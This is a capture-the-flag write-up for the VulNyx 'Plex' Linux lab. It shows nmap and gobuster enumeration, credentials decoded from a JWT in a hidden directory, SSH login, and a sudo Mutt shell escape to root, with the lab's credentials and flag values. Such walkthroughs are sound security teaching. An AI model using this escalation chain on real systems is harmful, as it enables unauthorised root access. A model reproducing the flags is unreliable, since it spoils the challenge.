---
title: "Plex | VulNyx Writeup"
date: 2026-12-18T23:00:10+05:30
description: "VulNyx Plex writeup covering hidden directory enumeration, JWT credential disclosure, SSH access, and sudo-based privilege escalation through Mutt."
summary: "Discovered credentials in a hidden web directory through a readable JWT payload, gained SSH access as mauro, and exploited a sudo-permitted Mutt shell escape to obtain root."
platform: "vulnyx"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/vulnyx/Plex.png"
tags: ["linux", "nmap", "service-enumeration", "non-standard-port", "web-enumeration", "robots-txt", "hidden-directory", "jwt", "credential-disclosure", "ssh", "sudo", "mutt", "shell-escape", "privilege-escalation", "root"]
skills: ["Nmap", "Service enumeration", "HTTP enumeration", "Gobuster", "robots.txt analysis", "JWT decoding", "Credential discovery", "SSH", "Sudo enumeration", "Mutt shell escape", "Linux privilege escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="Plex" src="/images/writeups/vulnyx/Plex.png" />

Plex is a Linux machine on VulNyx featuring an unusual service configuration, sensitive credential disclosure, and sudo-based privilege escalation. SSH and Apache are accessible through port 21, while a hidden web directory disclosed a JWT containing plaintext credentials for the `mauro` user. After gaining SSH access, a sudo misconfiguration allowing root execution of Mutt provided a shell escape to obtain root privileges.

The attack chain moves from non-standard service discovery → hidden web directory → JWT credential disclosure → SSH as `mauro` → sudo-enabled Mutt shell escape → root.

---

### Key Vulnerabilities

- `SSH` and `HTTP` services exposed on a non-standard port, creating an unusual service configuration.
- Sensitive credentials disclosed through a hidden web directory and a readable `JWT` payload.
- Plaintext username and password stored within `JWT` claims.
- Insecure sudo configuration allowing passwordless root execution of `/usr/bin/mutt`.
- Shell escape functionality in a privileged text-based application leading to root command execution.

---

## 🔎 Enumeration

### Port Scanning

First, scan the target IP address using Nmap to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.191
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.191
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-18 03:43 -0800
Nmap scan report for 192.168.29.191
Host is up (0.00030s latency).
Not shown: 65534 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u4 (protocol 2.0)
| ssh-hostkey: 
|   2048 56:9b:dd:56:a5:c1:e3:52:a8:42:46:18:5e:0c:12:86 (RSA)
|   256 1b:d2:cc:59:21:50:1b:39:19:77:1d:28:c0:be:c6:82 (ECDSA)
|_  256 9c:e7:41:b6:ad:03:ed:f5:a1:4c:cc:0a:50:79:1c:20 (ED25519)
|_ftp-bounce: ERROR: Script execution failed (use -d to debug)
MAC Address: 08:00:27:98:BB:9A (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 34.87 seconds
```

We discovered an unusual configuration.

Port `21` is commonly associated with FTP, but the Nmap scan identifies an OpenSSH service running on it.

This suggests that SSH has been configured to listen on a non-standard port.

### Confirming the SSH Service

Attempt to connect to the target using SSH on port `21`.

```bash
$ ssh -p21 root@192.168.29.191
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
root@192.168.29.191's password:
```

The server prompts for a password, confirming that the SSH service is accessible on this port.

Since we do not have credentials yet, move on to web enumeration.

### Web Server Enumeration

Use `curl` to inspect the HTTP response on port `21`.

```bash
curl -I 192.168.29.191:21
```

**Output:**

```text
$ curl -I 192.168.29.191:21 
HTTP/1.1 200 OK
Date: Fri, 18 Dec 2026 11:53:04 GMT
Server: Apache/2.4.38 (Debian)
Last-Modified: Wed, 28 Feb 2024 17:50:38 GMT
ETag: "31-61274c7cf8519"
Accept-Ranges: bytes
Content-Length: 49
Content-Type: text/html
```

Interestingly, the same port responds to HTTP requests and identifies an Apache web server.

Retrieve the page content:

```bash
curl http://192.168.29.191:21/
```

**Output:**

```text
$ curl  http://192.168.29.191:21/  

Hello Bro!
You only need a port to be happy...
```

The message hints that the port itself may be an important part of the challenge.

### Directory Enumeration

Use Gobuster to enumerate web directories and files.

```bash
gobuster dir -u http://192.168.29.191:21/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Results:**

```text
$ gobuster dir -u http://192.168.29.191:21/ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.191:21/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.hta                 (Status: 403) [Size: 279]
.htaccess            (Status: 403) [Size: 279]
.htpasswd            (Status: 403) [Size: 279]
index.html           (Status: 200) [Size: 49]
robots.txt           (Status: 200) [Size: 58]
server-status        (Status: 200) [Size: 5053]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

The `robots.txt` file is particularly interesting because it may disclose directories that are hidden from normal browsing.

---

## 🔑 Credential Discovery – Hidden Directory and JWT

### Inspecting robots.txt

Retrieve the contents of `robots.txt`.

```bash
curl http://192.168.29.191:21/robots.txt
```

**Output:**

```text
$ curl  http://192.168.29.191:21/robots.txt 
User-agent: *
Disallow: /9a618248b64db62d15b300a07b00580b
```

The file reveals a disallowed directory: `/9a618248b64db62d15b300a07b00580b`.

Although the directory is disallowed for crawlers, it is still accessible directly.

### Accessing the Hidden Directory

Retrieve the contents of the discovered directory.

```bash
curl http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/
```

**Output:**

```text
$ curl  http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiIiLCJpYXQiOm51bGwsImV4cCI6bnVsbCwiYXVkIjoiIiwic3ViIjoiIiwiaWQiOiIxIiwidXNlcm5hbWUiOiJtYXVybyIsInBhc3N3b3JkIjoibUB1UjAxMjMhIn0.zMeVhhqARJ6YzuMtwahGQnegFDhF7r0BCPf3H9ljDIk
```

This appears to be a JSON Web Token (JWT).

The token uses the `HS256` signing algorithm.

### Decoding the JWT

A JWT consists of three Base64URL-encoded components: `Header.Payload.Signature`.

The payload can be decoded to inspect the stored claims.

Use the following command:

```bash
curl -s http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/ | cut -d '.' -f 2 | base64 -d 2>/dev/null | jq
```

**Decoded Payload:**

```json
$ curl -s http://192.168.29.191:21/9a618248b64db62d15b300a07b00580b/ | cut -d '.' -f 2 | base64 -d 2>/dev/null | jq

{
  "iss": "",
  "iat": null,
  "exp": null,
  "aud": "",
  "sub": "",
  "id": "1",
  "username": "mauro",
  "password": "m@uR0123!"
}

```

The JWT payload contains a username and password.

<badge color="success">Credentials discovered</badge>

```text
Username: mauro
Password: m@uR0123!
```

The token's payload is readable without its signing key. Decoding the payload does not verify the JWT signature, but the discovered credentials can now be tested against SSH.

---

## 🐚 Initial Access – mauro

###  SSH Login

Connect to the target using the discovered credentials.

```bash
ssh -p 21 mauro@192.168.29.191
```

**Output:**

```text
$ ssh -p21 mauro@192.168.29.191
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
mauro@192.168.29.191's password: 
mauro@plex:~$ id ; whoami ; hostname
uid=1000(mauro) gid=1000(mauro) grupos=1000(mauro)
mauro
plex
mauro@plex:~$ 
```

We have successfully logged in as `mauro`.

---

## 👑 Privilege Escalation – Mutt to Root

### Sudo Enumeration

Check the sudo permissions available to the current user.

```bash
sudo -l
```

**Output:**

```text
mauro@plex:~$ sudo -l
Matching Defaults entries for mauro on plex:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User mauro may run the following commands on plex:
    (root) NOPASSWD: /usr/bin/mutt
mauro@plex:~$ 
```

The `mauro` user is permitted to execute `/usr/bin/mutt` as root without entering a password.

### Understanding Mutt

`mutt` is a text-based email client commonly used on Linux and Unix-like systems.

It provides an interactive interface and supports shell escapes through its command interface.

Since the binary can be launched with root privileges through sudo, its shell escape functionality can potentially provide a `root` shell.

### Launching Mutt as Root

Execute Mutt with sudo.

```bash
sudo -u root /usr/bin/mutt
```

Mutt opens its interactive interface.

<img width="1918" height="938" alt="image" src="https://github.com/user-attachments/assets/a5475dd1-f4d0-4a38-9625-c915c20423e2" />

To launch a shell:

- Press `!` to access the shell command prompt.
- Leave the command prompt empty.
- Press Enter.

This invokes the default shell from the privileged Mutt process.

### Verifying Root Access

Once the shell opens, Verify:

```text
mauro@plex:~$ sudo -u root /usr/bin/mutt
root@plex:~# id; whoami ; hostname
uid=0(root) gid=0(root) grupos=0(root)
root
plex
root@plex:~# 
```

We have successfully escalated from `mauro` to `root`.

<badge color="success">Root access obtained</badge>

---

## 🏁 Retrieving the Flags

### User Flag

```bash
cat /home/mauro/user.txt
```

**Output:**

```text
root@plex:~# cat /home/mauro/user.txt 
05135a0133cbb692dc66761e5d99364a
```

### Root Flag

```bash
cat /root/root.txt
```

**Output:**

```text
root@plex:~# cat /root/root.txt 
943f08fb32181d5f8171332146f39e41
```



---

## Key Takeaways

- Never assume that a service is running on its default port.
- Nmap service detection can reveal unexpected services on non-standard ports.
- Inspect `robots.txt` because it may disclose hidden application paths.
- JWT payloads are Base64URL-encoded and can be decoded without the signing key.
- Decoding a JWT does not verify its signature or establish token authenticity.
- Avoid storing sensitive credentials in client-accessible JWT payloads.
- Always enumerate sudo permissions during privilege escalation.
- Applications with shell escape functionality can become dangerous when executed with elevated privileges.
- Restrict sudo permissions to commands that cannot provide unintended root access.

---

**Learn → Break → Defend → Repeat**

